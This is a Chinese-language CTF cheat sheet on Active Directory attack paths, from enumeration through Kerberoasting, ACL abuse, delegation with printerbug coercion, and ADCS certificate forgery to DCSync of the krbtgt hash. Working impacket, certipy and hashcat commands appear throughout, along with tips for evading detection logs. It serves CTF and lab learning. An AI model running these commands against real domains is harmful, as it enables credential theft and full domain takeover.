---
title: CTF Misc - Active Directory 攻击路径
categories:
  - misc
topics:
  - Kerberoasting
  - AS-REP
  - BloodHound
  - DCSync
  - 委派
  - ADCS
signals:
  - 域环境
  - Kerberos
  - BloodHound
  - 域控
  - SPN
load_when: 题目给域环境/域凭证，需要从普通域用户打到 Domain Admin 或拿域内 flag。
---

# CTF Misc - Active Directory 攻击路径

> **适用版本**: Windows Server 2016–2025 域、Kerberos v5、ADCS（Windows Server 2016+）
> **最后更新**: 2026-12-14
> **覆盖**: 域枚举、Kerberoasting/AS-REP（含 etype 与 hashcat 模式）、ACL 滥用、DCSync 三项复制权限、三种委派与 printerbug、ADCS ESC1/ESC6/ESC8、NTLM 中继与签名矩阵、BloodHound 路径
> **参考**: HackTricks AD、BloodHound 文档、impacket、Certipy、微软协议文档

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 题目给 `user:password` 与域名 `CORP.LOCAL`，或给一个已加入域的工作站 shell。
- 端口 88（Kerberos）、389/636（LDAP）、445（SMB）、5985（WinRM）、80/443（ADCS Web 注册）开放。
- 提示词出现 `GetUserSPNs`、`bloodhound`、`certipy`、`secretsdump`。
- 目标路径是 `\\dc\C$\flag.txt`、域控桌面或 `NTDS.dit`。

### 5 分钟检查清单

```bash
nxc smb dc.corp.local -u user -p pass                  # 域、签名、OS 版本
nxc ldap dc.corp.local -u user -p pass --users --groups --trusted-for-delegation
bloodhound-python -u user -p pass -d corp.local -ns dc.corp.local -c All
nxc smb dc.corp.local -u user -p pass -M ldap-checker   # LDAP 签名/通道绑定
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 普通域用户可查 LDAP | 枚举面打开，先拉 BloodHound |
| 某用户有 SPN | Kerberoasting，看 etype 选 hashcat 模式 |
| 用户属性 `DONT_REQ_PREAUTH` | AS-REP Roasting |
| 当前用户对高权对象有写 ACL | GenericAll/WriteDACL 提权链 |
| 存在 `TRUSTED_FOR_DELEGATION` | 非约束委派，可配合 printerbug |
| 存在 ADCS 且模板带 `ENROLLEE_SUPPLIES_SUBJECT` | ESC1 |
| SMB 未强制签名 | 仍有 NTLM 中继窗口（视目标版本） |

## 核心知识点

### 1. 域枚举：先分清「能读什么」

| 通道 | 端口 | 匿名/普通用户可见内容 | 依赖组件 |
| --- | --- | --- | --- |
| LDAP | 389/636 | 用户、组、SPN、ACL、委派属性 | 域控 LDAP |
| Kerberos | 88 | 可请求 TGT/TGS（需有效身份或可枚举用户名） | KDC |
| SMB | 445 | 共享、会话、签名策略、OS 版本 | 文件服务器/域控 |
| WinRM | 5985/5986 | 远程命令（需管理员组） | WinRM 服务 |
| RPC/DRSUAPI | 动态高位 | 目录复制（DCSync） | 域控 |
| HTTP(S) ADCS | 80/443 | 证书模板与注册端点 | CA Web 注册 |
| DNS | 53 | SRV 记录定位域控与 KDC | DNS 服务器 |

**为什么这么排**：第一列按「取证/攻击的先后顺序」排——LDAP 是唯一能以普通用户身份一次性拿到用户、组、SPN、ACL 四类信息的通道，所以永远第一步；Kerberos 排在第二是因为它不需要额外服务，但要先知道用户名；SMB 排第三是因为它同时提供「版本指纹」与「中继目标」两种用途；RPC/DRSUAPI 排到第五，是因为它只有在拿到复制权限之后才有意义，提前枚举只会浪费时间。相邻行的差别在「是否需要额外权限」：前四项普通域用户就能用，DRSUAPI 需要三项复制权限之一，ADCS HTTP 需要能访问 CA 的 Web 端点。

### 2. Kerberoasting：etype 决定 hashcat 模式

对带 SPN 的账户请求 TGS，票据用服务账户密钥加密，离线爆破：

```bash
impacket-GetUserSPNs corp.local/user:pass -dc-ip dc -request -outputfile spn.txt
```

| 票据加密类型 | 典型场景 | hashcat 模式 | 备注 |
| --- | --- | --- | --- |
| RC4-HMAC（etype 23） | 老域、`msDS-SupportedEncryptionTypes` 未设 | `-m 13100` | 最快，`$krb5tgs$23$*` 前缀 |
| AES128-CTS（etype 17） | 域强制 AES | `-m 19600` | `$krb5tgs$17$` |
| AES256-CTS（etype 18） | 域强制 AES（默认） | `-m 19700` | `$krb5tgs$18$`，最慢 |
| AS-REP RC4 | 关预认证且允许 RC4 | `-m 18200` | `$krb5asrep$23$` |
| AS-REP AES256 | 关预认证且强制 AES | `-m 19800` 系列 | 以 hashcat 示例哈希为准 |

**为什么这么排**：按「破解成本从低到高」排。RC4 的 TGS 只是一次 HMAC-MD5，单卡每秒百万级；AES 要走 PBKDF2/HMAC-SHA1 的完整 KDF，同一张卡慢两到三个数量级，所以同样是 Kerberoast，先看 etype 再决定要不要换字典。第三列的 `$krb5tgs$23$` 前缀是最快的判据：`-m 13100` 收 RC4 票据，把它喂给 `19600/19700` 会直接报 `Token length exception`；反过来把 AES 票据喂给 `13100` 也报同样的错，因此「模式选错」与「哈希损坏」在现象上无法区分，必须先看 etype。

### 3. AS-REP Roasting

对 `DONT_REQ_PREAUTH` 的账户，KDC 会在不验证身份的情况下返回用账户密钥加密的 AS-REP：

```bash
impacket-GetNPUsers corp.local/ -usersfile users.txt -dc-ip dc -format hashcat -outputfile asrep.txt
hashcat -m 18200 asrep.txt rockyou.txt
```

判据是属性位：`userAccountControl` 含 `0x400000`（`DONT_REQ_PREAUTH`）。这条路径不需要任何凭证，只需要用户名列表；缺点是只能打「关预认证」的账户，域里通常只有个别服务账户或遗留账户。

### 4. ACL 滥用：BloodHound 边与利用原语

| BloodHound 边 | 目标对象 | 利用原语 |
| --- | --- | --- |
| `GenericAll` | user | 重置密码、设 SPN 再 Kerberoast |
| `GenericAll` | group | 把自己/马甲账户加进组 |
| `GenericAll` | computer | 改 `msDS-AllowedToActOnBehalfOfOtherIdentity`（RBCD） |
| `WriteDACL` | 任意 | 给自己授 DCSync 或 `GenericAll` |
| `WriteOwner` | 任意 | 先接管对象再改 DACL |
| `ForceChangePassword` | user | 直接改密（不需要旧密码） |
| `AddMember` | group | 加入 Domain Admins 等高权组 |
| `AddKeyCredentialLink` | user/computer | Shadow Credentials，用证书走 PKINIT |

**为什么这么排**：按「利用后是否留下可见痕迹」从低到高排。`AddKeyCredentialLink` 与 `WriteDACL` 只改属性，事件日志里只有 5136 一条，过后删掉属性即可复原；`ForceChangePassword` 会触发 4724，目标用户下次登录就失败，属于「必然被发现」；`GenericAll on user` 排第一是因为它同时能完成前两种效果（改密或设 SPN），是通用起点。最后一列的「利用原语」是做题时的检索关键词：拿到边之后直接去搜工具名（`owneredit`、`dacledit`、`pywhisker`、`targetedKerberoast`），不要从零想命令。

### 5. DCSync：三项复制权限缺一不可

DCSync 不是「管理员特权」，而是「目录复制权限」，具体是三条扩展权限：

| 权限（GUID） | 作用 | 单独是否够 |
| --- | --- | --- |
| `DS-Replication-Get-Changes`（1131f6aa-9c07-11d1-f79f-00c04fc2dcd2） | 读普通属性变更 | 否 |
| `DS-Replication-Get-Changes-All`（1131f6ad-9c07-11d1-f79f-00c04fc2dcd2） | 读机密属性（含密码哈希） | 否 |
| `DS-Replication-Get-Changes-In-Filtered-Set`（89e95b76-444d-4c62-991a-0facbeda640c） | 读过滤集中的机密属性 | 否 |

`secretsdump -just-dc` 实际调用 `DsGetNCChanges`，三条缺一就报 `rpc_s_access_denied`：

```bash
impacket-secretsdump corp.local/user:pass@dc -just-dc-user krbtgt
```

另外两条容易忽略的前置：调用账户必须能连到域控的 DRSUAPI 动态端口（RPC 端点映射器 135 必须可达），以及账户不能被标记为「敏感不可委派」而被保护组策略限制。拿到 `krbtgt` 哈希后可伪造 Golden Ticket；拿到机器账户哈希可做 Silver Ticket。

### 6. 委派三兄弟：属性、前提与利用

| 类型 | 关键属性 | 前提 | 典型利用 |
| --- | --- | --- | --- |
| 非约束委派 | `TRUSTED_FOR_DELEGATION`（UAC 0x80000） | 目标账户可被强制认证 | printerbug/SpoolSample 抓 TGT |
| 约束委派 | `msDS-AllowedToDelegateTo` | 对目标账户有写权限或已是其所有者 | S4U2Self + S4U2Proxy |
| 基于资源的约束委派（RBCD） | `msDS-AllowedToActOnBehalfOfOtherIdentity` | 对目标计算机有写权限 + 一个可控机器账户 | 写属性后 S4U2Proxy |
| 协议转换 | `TRUSTED_TO_AUTH_FOR_DELEGATION`（UAC 0x1000000） | 仅服务账户 | 配合约束委派做跨协议 |

**为什么这么排**：按「所需权限从低到高」排。非约束委派只需要目标「愿意认证」——用 printerbug 让域控回连即可，攻击者不需要对域控有任何写权限；约束委派需要能改目标账户的 `msDS-AllowedToDelegateTo`，通常来自 ACL 链；RBCD 需要写目标计算机对象并自建机器账户（`MachineAccountQuota` 默认 10）。第四行单独列出是因为它常被误当成一种独立委派：它只是让服务账户在 S4U2Proxy 时能把任意协议的服务票据（如 `cifs/`）转成 Kerberos 票据，本身不产生新的权限。

printerbug 的强制认证面：`spoolss` 的 `RpcRemoteFindFirstPrinterChangeNotificationEx` 让目标域控主动向攻击者机器发起 SMB 认证，非约束委派账户收到 TGT 后 `ptt` 即可：

```bash
impacket-printerbug corp.local/user:pass@dc attacker-ip
impacket-getST -spn cifs/dc.corp.local -impersonate administrator corp.local/svc:pass
```

### 7. ADCS：ESC1 与 ESC6 是两个不同的开关

| 编号 | 根因 | 关键判据 | 利用 |
| --- | --- | --- | --- |
| ESC1 | 模板允许请求者指定 SAN | `ENROLLEE_SUPPLIES_SUBJECT` + 客户端认证 EKU | 请求 `administrator@corp.local` 证书 |
| ESC2 | 模板允许任意用途 | `Any Purpose` EKU 或空 EKU | 证书当客户端认证用 |
| ESC3 | 注册代理模板 | `Certificate Request Agent` EKU | 以代理身份代签 |
| ESC6 | CA 允许 SAN 覆盖 | `EDITF_ATTRIBUTESUBJECTALTNAME2` | 任意模板都能指定 SAN |
| ESC8 | HTTP 注册未开 EPA | Web 端点 + NTLM 中继 | 中继域控机器账户拿证书 |
| ESC9/ESC10 | 弱证书映射 | `CT_FLAG_NO_SECURITY_EXTENSION` | 改 UPN 后 PKINIT |

**为什么这么排**：ESC1 与 ESC6 常被混为一谈，区别在「谁决定 SAN」：ESC1 是模板级开关 `ENROLLEE_SUPPLIES_SUBJECT`，只影响该模板；ESC6 是 CA 级开关 `EDITF_ATTRIBUTESUBJECTALTNAME2`，打开后任何模板都能在请求里塞 SAN。做题时先 `certipy-ad find -vulnerable` 看它报的是模板还是 CA，再选利用路径：模板级用 `certipy-ad req -template`，CA 级用任意可注册模板加 `-upn`。ESC8 排在最后是因为它依赖网络位置（能中继到 HTTP 端点）且 2023 年后 EPA 强制让窗口收窄，属于「环境对了才成立」的路径。

```bash
certipy-ad find -u user@corp.local -p pass -dc-ip dc -vulnerable
certipy-ad req -u user@corp.local -p pass -ca CORP-CA -template Vuln -upn administrator@corp.local
certipy-ad auth -pfx administrator.pfx -dc-ip dc
```

### 8. NTLM 中继：先看签名矩阵

| 目标协议 | 默认签名/保护 | 可中继条件 |
| --- | --- | --- |
| SMB | Server 2025/11 24H2 起默认强制 | 旧系统或显式关闭签名 |
| LDAP | 未开 `LdapEnforceChannelBinding` | 可中继（EPA 关） |
| LDAP(S) | 通道绑定 + 签名 | 不可中继 |
| HTTP ADCS | 未开 EPA | 可中继到 `/certsrv` |
| MSSQL | 未强制登录加密 | 可中继（`xp_dirtree` 触发） |
| WinRM | 需 Kerberos/Negotiate | 一般不可 |

**为什么这么排**：按「默认配置下的可用性」排。SMB 中继是十年前的标配，但 Server 2025 与 Win11 24H2 把签名变成默认强制，旧 writeup 直接照抄会失败；LDAP 中继排在第二是因为它不需要目标主动认证，只要 `LdapEnrol...` 关闭且攻击者能发起 LDAP 请求，常用 `ntlmrelayx -t ldap://dc --add-computer` 加机器账户；ADCS HTTP 排第三，是因为它把「中继」变成「拿证书」，一步到位但要 EPA 关闭。判断当前环境只需要一条 `nxc smb dc -u user -p pass` 看 signing 字段，再配合 `nxc ldap -M ldap-checker`。

### 9. 时效性：当前版本窗口与失效分层

- **分层口径**：L1 规范/协议层（Kerberos 票据语义、NTLM 挑战响应、SMB/LDAP 签名要求）｜L2 实现/库层（impacket、Certipy、NetExec、BloodHound 的具体版本行为）｜L3 工具/环境层（Windows Server 2025 默认策略、时钟同步、端口暴露）｜L4 题型/出题层（靶场式 AD 题与 CTF 单域题的差别）。
- **L1｜Kerberoasting**：仍然成立。变化只在加密类型：域强制 AES 后拿到 etype 17/18，hashcat 换成 `19600/19700`，判据是先看票据前缀再选模式。
- **L1｜AS-REP Roasting**：仍然成立。判据是 `DONT_REQ_PREAUTH`；`-m 18200` 只对 RC4 票据有效，AES 票据要换对应模式。
- **L1｜NTLM 中继**：已收窄。Windows 11 24H2 与 Server 2025 起 SMB 默认强制签名，主路径退到未开 EPA 的 LDAP 与 ADCS HTTP 端点。
- **L1｜NTLMv1**：已失效。24H2/Server 2025 移除 NTLMv1，且微软已把 NTLM 整体标记 deprecated。
- **L2｜impacket 套件**：仍然成立。0.12/0.13 线命令名与参数基本未变；Python 3.13 下先确认 pyOpenSSL/cryptography 可用。
- **L2｜Certipy 与 ADCS**：条件可用。ESC1 判定逻辑未变；ESC8 依赖 EPA 未开，2023 年后默认窗口收窄。
- **L3｜NetExec（nxc）**：仍然成立。`cme` 已让位于 `nxc`，老镜像里 `crackmapexec` 行为可能不同。
- **L3｜5 分钟时钟容忍**：仍然成立。偏差超 5 分钟报 `KRB_AP_ERR_SKEW`，容器里先对齐时间。
- **L4｜题型重心**：条件可用。CTF 题更多走「ADCS 提权 + 委派」组合，纯 Kerberoast 已降为热身。
- **验证**：`nxc smb <dc> -u user -p pass` 的 signing 字段确认中继窗口，`GetUserSPNs -request` 的 etype 确认 hashcat 模式，两步即可判定本文主路径是否成立。

## 攻击链与解题流程

### Step 1：确认身份、域与时钟

**前置条件**：题目给一对域凭证（或一个域内机器 shell 里能读到 LSA 缓存）。

**命令**：

```bash
date -u; rdate -n dc.corp.local    # 或 ntpdate dc.corp.local
nxc smb dc.corp.local -u user -p 'pass' -d corp.local
nxc ldap dc.corp.local -u user -p 'pass' -d corp.local --users | head -20
```

**预期输出**：`nxc smb` 返回 `SMB 10.0.0.10 445 DC [*] Windows Server 2022 ... (name:DC) (domain:corp.local) (signing:True)`；`nxc ldap --users` 列出至少 20 个 `sAMAccountName`。时钟偏差必须在 ±5 分钟内，否则后续 Kerberos 全报 skew。

**失败分支**：
- `STATUS_LOGON_FAILURE` → 密码错或账户锁定，换 `-H` 传 NT 哈希（若题目给哈希）。
- `signing:True` 与题目假设的「可中继」矛盾 → 立即放弃 NTLM 中继路线，转 Kerberos/ADCS。
- `nxc ldap` 报 `invalidCredentials` 但 SMB 成功 → 是 LDAP 签名/通道绑定要求，改用 `-k` 或退到 `bloodhound-python` 走 LDAP 389。

### Step 2：枚举并导入 BloodHound

**前置条件**：Step 1 确认普通域用户可读 LDAP；需要最短路径到 Domain Admins。

**命令**：

```bash
bloodhound-python -u user -p pass -d corp.local -ns dc.corp.local -c All --zip
# 或
nxc ldap dc.corp.local -u user -p pass -d corp.local --bloodhound --collection All --dns-server dc.corp.local
```

**预期输出**：生成 `20241215_*.zip`，内含 `users.json`/`groups.json`/`computers.json`/`gpos.json`/`ous.json`（五类文件齐全）。导入 BloodHound CE 后能跑出 `Shortest Paths to Domain Admins`，且路径上至少一条边属于 `GenericAll`/`WriteDACL`/`MemberOf`/`AllowedToDelegate`。

**失败分支**：
- 只生成 `users.json` 与 `computers.json` → 采集模块不全，用 `-c All` 重跑或补 `-c ACL,ObjectProps,Default`。
- `DNS resolution failed` → 加 `-ns <dc-ip>` 或在 `/etc/hosts` 写 `dc.corp.local`。
- 导入 CE 后图为空 → 版本不匹配（老 BloodHound 4.x 的 zip 与 CE 5.x 结构不同），用 `bloodhound-python -c All --zip` 的新格式重采。

### Step 3：Kerberoast / AS-REP 拿服务账户

**前置条件**：Step 2 已列出带 SPN 或 `DONT_REQ_PREAUTH` 的账户；本机有 hashcat。

**命令**：

```bash
impacket-GetUserSPNs corp.local/user:pass -dc-ip dc -request -outputfile spn.txt
head -1 spn.txt | cut -c1-40        # 看 $krb5tgs$23/17/18
hashcat -m 13100 spn.txt rockyou.txt -r rules/best64.rule
impacket-GetNPUsers corp.local/ -usersfile users.txt -dc-ip dc -format hashcat -outputfile asrep.txt
hashcat -m 18200 asrep.txt rockyou.txt
```

**预期输出**：`spn.txt` 首个哈希前缀为 `$krb5tgs$23$`（RC4）或 `$krb5tgs$18$`（AES256）；hashcat 在几分钟内报 `Status: Cracked`，`--show` 得到明文。AS-REP 同理得到 `$krb5asrep$23$`。

**失败分支**：
- `No entries found` → 当前用户无读 SPN 权限，或域内没有 SPN 账户，转 Step 4 的 ACL/委派路径。
- hashcat 报 `Token length exception` → 模式与 etype 不匹配（AES 票据喂了 13100），按前缀换 `19600/19700`。
- 跑满字典未破解 → 服务账户是托管服务账户（gMSA，120 位随机密码），该路径到此为止，转 ADCS 或 ACL。

### Step 4：选提权面（ACL / 委派 / ADCS）

**前置条件**：Step 2 的图里存在可写 ACL、委派属性或 ADCS 模板；Step 3 可能已拿到服务账户。

**命令**：

```bash
# ACL：给自己加 DCSync
impacket-dacledit -action write -rights DCSync -principal user -target 'DC=corp,DC=local' corp.local/user:pass
# 非约束委派 + printerbug
impacket-printerbug corp.local/svc:pass@dc attacker-ip
impacket-getST -spn cifs/dc.corp.local -impersonate administrator corp.local/svc:pass
# ADCS ESC1
certipy-ad find -u user@corp.local -p pass -dc-ip dc -vulnerable
certipy-ad req -u user@corp.local -p pass -ca CORP-CA -template Vuln -upn administrator@corp.local
```

**预期输出**：`dacledit` 返回 `DACL modified successfully`；printerbug 在 `ntlmrelayx`/`Responder` 侧收到来自 DC 的机器账户 TGT；`certipy req` 写出 `administrator.pfx` 与证书 PEM。

**失败分支**：
- `dacledit` 报 `Could not modify object, the server returned an error` → 当前账户无 `WriteDACL`，回 BloodHound 查 `Owns` 先 `owneredit` 再改。
- printerbug 无回连 → 目标禁了 Spooler（`Spooler` 服务停止），改用 `PetitPotam`（EFSRPC）或 `dfscoerce`。
- `certipy find` 报 `No ADCS found` → CA 未暴露 Web 注册或模板不可读，改查 `ESC8` 的 `/certsrv` 是否存在，或转约束委派。

### Step 5：DCSync / 证书登录拿最终权限

**前置条件**：Step 4 已具备三项复制权限、域管票据或域管证书。

**命令**：

```bash
impacket-secretsdump corp.local/administrator:pass@dc -just-dc-user krbtgt
certipy-ad auth -pfx administrator.pfx -dc-ip dc
nxc smb dc.corp.local -u administrator -H <ntlm> --exec-method smbexec -x 'type C:\Users\Administrator\Desktop\flag.txt'
```

**预期输出**：`secretsdump` 输出 `krbtgt:502:aad3b435b51404ee...:...:::`；`certipy auth` 打印 `Got TGT` 并写出 `administrator.ccache`；最后一条命令回显 flag 内容。

**失败分支**：
- `secretsdump` 报 `rpc_s_access_denied` → 三项复制权限不全（常见是只给了 `Get-Changes`），回 ACL 表核对 GUID。
- `certipy auth` 报 `KDC_ERR_PADATA_TYPE_NOSUPP` → 证书缺客户端认证 EKU 或域控未启用 PKINIT，改走 `-template` 重签。
- SMB 执行被拦 → 目标有 EDR/AppLocker，改用 WinRM（5985）或计划任务写入。

## 常见变体与绕过

- **Kerberos 仅**：445 关闭时用 88 + LDAP 389，全流程 `-k` 走 ccache。
- **禁用 NTLM**：改走 PKINIT（证书）或 Kerberos 委派，Responder 路线作废。
- **受保护用户/敏感不可委派**：`Protected Users` 组账户不能委派、不能 NTLM，改打 ACL 或 ADCS。
- **Tier 0 隔离**：工作站到域控需额外一跳（如 `AllowedToAct` 链），BloodHound 路径会显示多段。
- **gMSA 服务账户**：Kerberoast 拿到但不可破，转 `msDS-GroupMSAMembership` 读权限。
- **ADCS 模板隐藏**：`certipy find -stealth` 只报可注册模板，避免触发 4886/4887 告警。
- **日志告警**：Kerberoast 触发 4769（`0x40810000`），控制频率并优先 AES 票据。
- **域信任跨域**：`-target-domain` 参数走信任方向，SID 过滤（SID Filtering）要先确认。
- **只读域控（RODC）**：密码哈希不在本地，DCSync 要打到可写 DC。

## 工具与脚本模板

- `nxc`（NetExec） — SMB/LDAP/WinRM 枚举与签名检查
- `bloodhound-python` — 采集 AD 图数据
- `impacket-GetUserSPNs` — Kerberoast 票据请求
- `impacket-GetNPUsers` — AS-REP Roasting
- `impacket-secretsdump` — DCSync 与本地哈希导出
- `impacket-dacledit` / `impacket-owneredit` — ACL 改写
- `impacket-getST` — S4U2Self/S4U2Proxy 申请服务票据
- `impacket-printerbug` — Spooler 强制认证
- `certipy-ad` — ADCS 发现、请求与 PKINIT 认证
- `hashcat` — 票据离线破解
- `Rubeus` — Windows 侧票据操作（`kerberoast`/`asktgt`）
- `mimikatz` — `lsadump::dcsync` 与 `sekurlsa`

```python
# 只读脚本：从 BloodHound 的 users.json 里筛出可打目标（SPN / 关预认证 / 非约束委派）
import json
import sys

UAC_DONT_REQ_PREAUTH = 0x400000
UAC_TRUSTED_FOR_DELEGATION = 0x80000

def load(path):
    with open(path, encoding='utf-8') as fh:
        data = json.load(fh)
    return data.get('data', data)

def main(users_json):
    for obj in load(users_json):
        props = obj.get('Properties') or {}
        uac = props.get('useraccountcontrol') or 0
        spns = props.get('serviceprincipalnames') or []
        flags = []
        if spns:
            flags.append('SPN')
        if uac & UAC_DONT_REQ_PREAUTH:
            flags.append('NO_PREAUTH')
        if uac & UAC_TRUSTED_FOR_DELEGATION:
            flags.append('UNCONSTRAINED_DELEG')
        if flags:
            print(f"{props.get('samaccountname', obj.get('ObjectIdentifier')):30s} {','.join(flags)}")

if __name__ == '__main__':
    main(sys.argv[1])
```

脚本只读 JSON、不连域控，用于离线作业（题目只给 BloodHound 采集包时），三个判据对应第 2/3/6 节的入口。

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| 时钟偏差超 5 分钟 | `KRB_AP_ERR_SKEW` | `rdate -n dc` 或 `ntpdate` 对齐 |
| DNS 解析失败 | `nxc ldap` 找不到域控 | 加 `-dc-ip`/`-ns` 或在 hosts 写域名 |
| hashcat 模式错 | `Token length exception` | 看 `$krb5tgs$23/17/18$` 前缀选 13100/19600/19700 |
| 复制权限不全 | `rpc_s_access_denied` | 核对三条复制 GUID，缺一不可 |
| 把 ESC6 当 ESC1 | `certipy req` 报模板不可写 SAN | 先 `find` 区分模板级还是 CA 级开关 |
| 中继目标已强制签名 | 中继成功但认证失败 | 看 `signing:True` 换 LDAP/ADCS 端点 |
| gMSA 账户硬破 | 字典跑完未出 | 该账户密码 120 位随机，转 ACL 路径 |
| 委派属性被保护组限制 | `getST` 报 `KDC_ERR_BADOPTION` | 目标在 Protected Users 组，改打 ACL |

## 进阶方向

- 域信任与跨域 SID 历史（SIDHistory 注入）。
- ADCS 其余 ESC（ESC2–ESC15）与证书模板 ACL。
- Kerberos 中继（Bronze Bit、`CVE-2020-17049`）。
- Shadow Credentials 与 `msDS-KeyCredentialLink`。
- Entra ID 混合环境（PHS/PTA 与 Connect 同步账户）。

## 参考来源

- [HackTricks - Active Directory Methodology](https://hacktricks.wiki/en/windows-hardening/active-directory-methodology/index.html) — 访问于 2026-12-14
- [BloodHound 文档](https://bloodhound.specterops.io/) — 访问于 2026-12-14
- [impacket](https://github.com/fortra/impacket) — 访问于 2026-12-14
- [NetExec](https://github.com/Pennyw0rth/NetExec) — 访问于 2026-12-14
- [Certipy](https://github.com/ly4k/Certipy) — 访问于 2026-12-14
- [微软 MS-DRSR 协议（目录复制）](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-drsr/) — 访问于 2026-12-14
- [微软 ADCS 模板与 ESC 研究（SpecterOps）](https://posts.specterops.io/certified-pre-owned-d95910965cd2) — 访问于 2026-12-14
- [PayloadsAllTheThings - AD Attack](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md) — 访问于 2026-12-14
